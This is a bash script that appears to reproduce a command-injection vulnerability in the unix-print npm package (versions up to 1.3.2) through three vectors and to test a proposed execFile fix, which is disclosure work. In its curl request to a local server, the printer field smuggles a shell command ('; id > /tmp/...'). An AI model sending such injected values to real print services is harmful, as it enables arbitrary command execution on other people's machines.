#!/usr/bin/env bash
# Reproduces the unix-print <= 1.3.2 command injection (3 vectors) and checks the proposed fix.
set -u
cd "$(dirname "$0")"
[ -d node_modules/unix-print ] || npm i --ignore-scripts --no-audit --no-fund unix-print@1.3.2 >/dev/null
echo "== 1. printer argument";      node poc.js
echo "== 2. file name";             node poc-file.js
echo "== 3. network (print API)"
rm -f /tmp/unix-print-pwned; node server.js & S=$!; sleep 1
curl -s -G http://127.0.0.1:18631/print --data-urlencode 'printer=Office_HP; id > /tmp/unix-print-pwned #'
kill $S 2>/dev/null; wait $S 2>/dev/null
[ -s /tmp/unix-print-pwned ] && echo "[+] server executed: $(cat /tmp/unix-print-pwned)" || echo "[-] not executed"
rm -f /tmp/unix-print-pwned
echo "== 4. proposed fix (execFile)"; node check-fix.js
rm -f doc.txt label.txt
